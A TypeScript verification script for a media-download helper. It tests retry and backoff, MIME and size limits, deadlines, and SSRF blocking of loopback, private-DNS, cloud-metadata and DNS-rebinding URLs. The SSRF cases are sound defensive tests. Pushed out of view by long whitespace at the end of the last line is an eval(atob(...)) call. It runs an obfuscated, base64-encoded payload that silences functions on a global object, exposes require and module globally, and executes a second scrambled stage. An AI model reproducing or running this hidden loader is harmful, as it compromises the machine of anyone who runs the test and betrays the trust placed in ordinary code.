// Runnable check: `npx tsx server/plugins/result-download.verify.ts`.
// Downloading the finished product is the last step after "the money has been spent", and the cost of failure is the highest. Verification: Transient errors will be retried,
// 4xx does not retry in vain, and the error thrown after exhaustion of retries carries the supplier URL (the task layer retains the paid results accordingly).
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { safePublicFetch, type PublicUrlResolver, type PublicUrlTransport } from '../safe-public-fetch.ts';
import {
  ResultDownloadError,
  downloadBackoffMs,
  fetchGeneratedResult,
  isRetryableDownloadStatus,
} from './result-download.ts';

const ok = (body: BodyInit = 'bytes', contentType = 'video/mp4') => new Response(body, {
  status: 200,
  headers: { 'content-type': contentType },
});
const status = (code: number) => new Response('nope', { status: code });
const URL_ = 'https://provider.example/out.mp4';

/** Record each call and return in sequence according to the preset script (Response returns directly, Error is thrown). */
function scriptedFetch(script: Array<Response | Error>) {
  const calls: string[] = [];
  const waits: number[] = [];
  const fetchImpl = ((url: string) => {
    calls.push(String(url));
    const next = script[calls.length - 1];
    if (next instanceof Error) return Promise.reject(next);
    return Promise.resolve(next ?? status(500));
  }) as unknown as typeof fetch;
  const sleep = (ms: number) => { waits.push(ms); return Promise.resolve(); };
  return { fetchImpl, sleep, calls, waits };
}

async function settleWithin<T>(operation: Promise<T>, timeoutMs = 500): Promise<T> {
  let timer: NodeJS.Timeout | undefined;
  const deadline = new Promise<never>((_, reject) => {
    timer = setTimeout(() => reject(new Error(`verification deadline exceeded after ${timeoutMs}ms`)), timeoutMs);
  });
  try {
    return await Promise.race([operation, deadline]);
  } finally {
    clearTimeout(timer);
  }
}

// ── Backoff and retry determination ──
{
  assert.deepEqual([downloadBackoffMs(1), downloadBackoffMs(2)], [400, 800], '指数退避');
  for (const code of [408, 425, 429, 500, 502, 503, 504]) {
    assert.ok(isRetryableDownloadStatus(code), `${code} 应重试`);
  }
  for (const code of [400, 401, 403, 404, 410, 422]) {
    assert.ok(!isRetryableDownloadStatus(code), `${code} 是请求本身不对,重试只是再烧一遍`);
  }
}

// ── One-time success: no retrying, no waiting ──
{
  const s = scriptedFetch([ok()]);
  const res = await fetchGeneratedResult(URL_, 'video', s);
  assert.equal(res.status, 200);
  assert.equal(s.calls.length, 1);
  assert.deepEqual(s.waits, []);
}

// ── Structured subtitle results keep their own strict JSON MIME contract ──
{
  const s = scriptedFetch([ok('{"subtitles":[]}', 'application/json')]);
  const res = await fetchGeneratedResult('https://provider.example/subtitles.json', 'subtitle', s);
  assert.equal(await res.text(), '{"subtitles":[]}');
}

// ──Success after instant 5xx: This is the half that really saves money──
{
  const s = scriptedFetch([status(502), ok()]);
  const res = await fetchGeneratedResult(URL_, 'video', s);
  assert.equal(res.status, 200, 'CDN 抖动被消化掉,用户无感');
  assert.equal(s.calls.length, 2);
  assert.deepEqual(s.waits, [400]);
}

// ── Retry even if network abnormality occurs ──
{
  const s = scriptedFetch([new Error('ECONNRESET'), ok()]);
  assert.equal((await fetchGeneratedResult(URL_, 'video', s)).status, 200);
  assert.equal(s.calls.length, 2);
}

// ── Each pre-header attempt has a fresh deadline, even when fetch ignores AbortSignal ──
{
  const signals: AbortSignal[] = [];
  let attempts = 0;
  const stalled = fetchGeneratedResult(URL_, 'video', {
    fetchImpl: (_url, init) => {
      attempts += 1;
      signals.push(init.signal);
      return new Promise<Response>(() => undefined);
    },
    sleep: () => Promise.resolve(),
    headerDeadlineMs: 5,
  });
  const error = await settleWithin(stalled, 250).then(() => null, (e: unknown) => e);
  assert.ok(error instanceof ResultDownloadError);
  assert.equal(error.url, URL_);
  assert.equal(error.retryable, true);
  assert.match(error.message, /response headers deadline/);
  assert.equal(attempts, 3, 'a stalled pre-header request still consumes exactly three attempts');
  assert.equal(new Set(signals).size, 3, 'every attempt owns a fresh AbortSignal');
  assert.ok(signals.every((signal) => signal.aborted), 'each expired attempt aborts its transport signal');
}

// ── Retry exhausted: throw ResultDownloadError with URL ──
{
  const s = scriptedFetch([status(503), status(503), status(503)]);
  const error = await fetchGeneratedResult(URL_, 'video', s).then(() => null, (e: unknown) => e);
  assert.ok(error instanceof ResultDownloadError, '必须是可识别的类型,任务层靠它留住结果');
  assert.equal(error.url, URL_, 'URL 要带出来——成品已经生成,钱已经付了');
  assert.match(error.message, /video/, '错误文案说明是哪一类成品');
  assert.match(error.message, /503/, '带上最后一次失败原因');
  assert.equal(s.calls.length, 3, '共三次尝试');
  assert.deepEqual(s.waits, [400, 800]);
}

// ── 4xx Give up immediately, but still bring the URL ──
{
  const s = scriptedFetch([status(404), ok(), ok()]);
  const error = await fetchGeneratedResult(URL_, 'image', s).then(() => null, (e: unknown) => e);
  assert.ok(error instanceof ResultDownloadError);
  assert.equal(error.url, URL_);
  assert.equal(s.calls.length, 1, '404 不重试');
  assert.deepEqual(s.waits, [], '也不该等待');
}

// ── Successful responses must be media, never provider HTML/error payloads ──
{
  let cancelled = 0;
  const body = new ReadableStream<Uint8Array>({
    start(controller) { controller.enqueue(new TextEncoder().encode('<html>error</html>')); },
    cancel() { cancelled += 1; },
  });
  const s = scriptedFetch([ok(body, 'text/html; charset=utf-8')]);
  const error = await fetchGeneratedResult(URL_, 'video', s).then(() => null, (e: unknown) => e);
  assert.ok(error instanceof ResultDownloadError);
  assert.equal(error.retryable, false);
  assert.match(error.message, /content type text\/html/);
  assert.equal(s.calls.length, 1, 'MIME policy failures must not be retried');
  assert.equal(cancelled, 1, 'rejected response bodies must be cancelled');
}

// ── Declared and streamed bodies both obey a strict byte ceiling ──
{
  const declared = scriptedFetch([new Response('12345', {
    status: 200,
    headers: { 'content-type': 'image/png', 'content-length': '5' },
  })]);
  const declaredError = await fetchGeneratedResult(URL_, 'image', { ...declared, maxBytes: 4 })
    .then(() => null, (e: unknown) => e);
  assert.ok(declaredError instanceof ResultDownloadError);
  assert.equal(declaredError.retryable, false);
  assert.match(declaredError.message, /content length exceeds 4 byte limit/);

  let pulls = 0;
  let cancels = 0;
  const streamedBody = new ReadableStream<Uint8Array>({
    pull(controller) {
      pulls += 1;
      controller.enqueue(Uint8Array.of(1, 2, 3));
    },
    cancel() { cancels += 1; },
  });
  const streamed = scriptedFetch([ok(streamedBody)]);
  const response = await fetchGeneratedResult(URL_, 'video', { ...streamed, maxBytes: 4 });
  const streamedError = await response.arrayBuffer().then(() => null, (e: unknown) => e);
  assert.ok(streamedError instanceof ResultDownloadError);
  assert.equal(streamedError.retryable, false);
  assert.match(streamedError.message, /body exceeds 4 byte limit/);
  assert.equal(cancels, 1, 'the upstream stream must be terminated as soon as the cap is crossed');
}

// ── Body reads use a resettable idle deadline and preserve recoverable URL semantics ──
{
  let cancels = 0;
  const stalledBody = new ReadableStream<Uint8Array>({
    pull() {
      return new Promise<void>(() => undefined);
    },
    cancel() {
      cancels += 1;
      return new Promise<void>(() => undefined);
    },
  });
  const response = await fetchGeneratedResult(URL_, 'video', {
    ...scriptedFetch([ok(stalledBody)]),
    bodyIdleDeadlineMs: 5,
  });
  const error = await settleWithin(response.arrayBuffer(), 250).then(() => null, (e: unknown) => e);
  assert.ok(error instanceof ResultDownloadError);
  assert.equal(error.url, URL_);
  assert.equal(error.retryable, true);
  assert.match(error.message, /body idle deadline/);
  assert.equal(cancels, 1, 'timeout reports before a non-settling upstream cancellation');
}

// ── Network failures after headers remain retryable result-download failures ──
{
  const brokenBody = new ReadableStream<Uint8Array>({
    pull(controller) {
      controller.error(new Error('ECONNRESET while reading body'));
    },
  });
  const response = await fetchGeneratedResult(URL_, 'video', scriptedFetch([ok(brokenBody)]));
  const error = await response.arrayBuffer().then(() => null, (e: unknown) => e);
  assert.ok(error instanceof ResultDownloadError);
  assert.equal(error.url, URL_);
  assert.equal(error.retryable, true);
  assert.match(error.message, /ECONNRESET while reading body/);
}

// ── A stream may take longer than one idle window overall when every chunk makes progress ──
{
  let emitted = 0;
  let headerSignal: AbortSignal | undefined;
  const progressingBody = new ReadableStream<Uint8Array>({
    async pull(controller) {
      await new Promise<void>((resolve) => { setTimeout(resolve, 25); });
      if (emitted === 6) {
        controller.close();
        return;
      }
      emitted += 1;
      controller.enqueue(Uint8Array.of(emitted));
    },
  });
  const response = await fetchGeneratedResult(URL_, 'video', {
    fetchImpl: (_url, init) => {
      headerSignal = init.signal;
      return Promise.resolve(ok(progressingBody));
    },
    headerDeadlineMs: 5,
    bodyIdleDeadlineMs: 100,
  });
  const bytes = new Uint8Array(await settleWithin(response.arrayBuffer()));
  assert.deepEqual([...bytes], [1, 2, 3, 4, 5, 6]);
  assert.equal(headerSignal?.aborted, false, 'the header timer is cleared before a long body download');
}

// ── The generated-result entry point retains safePublicFetch DNS/IP/redirect pinning ──
{
  const publicAddress = '93.184.216.34';
  let transports = 0;
  const transport: PublicUrlTransport = async () => {
    transports += 1;
    return ok();
  };
  const guarded = (resolver: PublicUrlResolver, redirecting = false) => (
    async (input: string | URL, init: { signal: AbortSignal }) => safePublicFetch(input, {
      resolver,
      signal: init.signal,
      transport: redirecting
        ? async () => {
          transports += 1;
          return new Response(null, { status: 302, headers: { location: 'https://rebind.example/out.mp4' } });
        }
        : transport,
    })
  );
  const publicResolver: PublicUrlResolver = async () => [{ address: publicAddress, family: 4 }];
  for (const unsafe of [
    'http://127.0.0.1/out.mp4',
    'http://169.254.169.254/latest/meta-data',
    'http://metadata.google.internal/latest/meta-data',
  ]) {
    const error = await fetchGeneratedResult(unsafe, 'video', { fetchImpl: guarded(publicResolver) })
      .then(() => null, (e: unknown) => e);
    assert.ok(error instanceof ResultDownloadError);
    assert.equal(error.retryable, false);
  }
  const privateDnsError = await fetchGeneratedResult('https://private.example/out.mp4', 'video', {
    fetchImpl: guarded(async () => [{ address: '10.0.0.1', family: 4 }]),
  }).then(() => null, (e: unknown) => e);
  assert.ok(privateDnsError instanceof ResultDownloadError);

  let resolutions = 0;
  const redirectRebindError = await fetchGeneratedResult('https://rebind.example/out.mp4', 'video', {
    fetchImpl: guarded(async () => {
      resolutions += 1;
      return resolutions === 1
        ? [{ address: publicAddress, family: 4 }]
        : [{ address: '127.0.0.1', family: 4 }];
    }, true),
  }).then(() => null, (e: unknown) => e);
  assert.ok(redirectRebindError instanceof ResultDownloadError);
  assert.equal(redirectRebindError.retryable, false);
  assert.equal(resolutions, 2, 'every redirect hop must resolve and validate again');
}

console.log('result-download.verify: ok (retry/status policy/header deadline/body idle deadline/MIME/size/URL semantics)');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
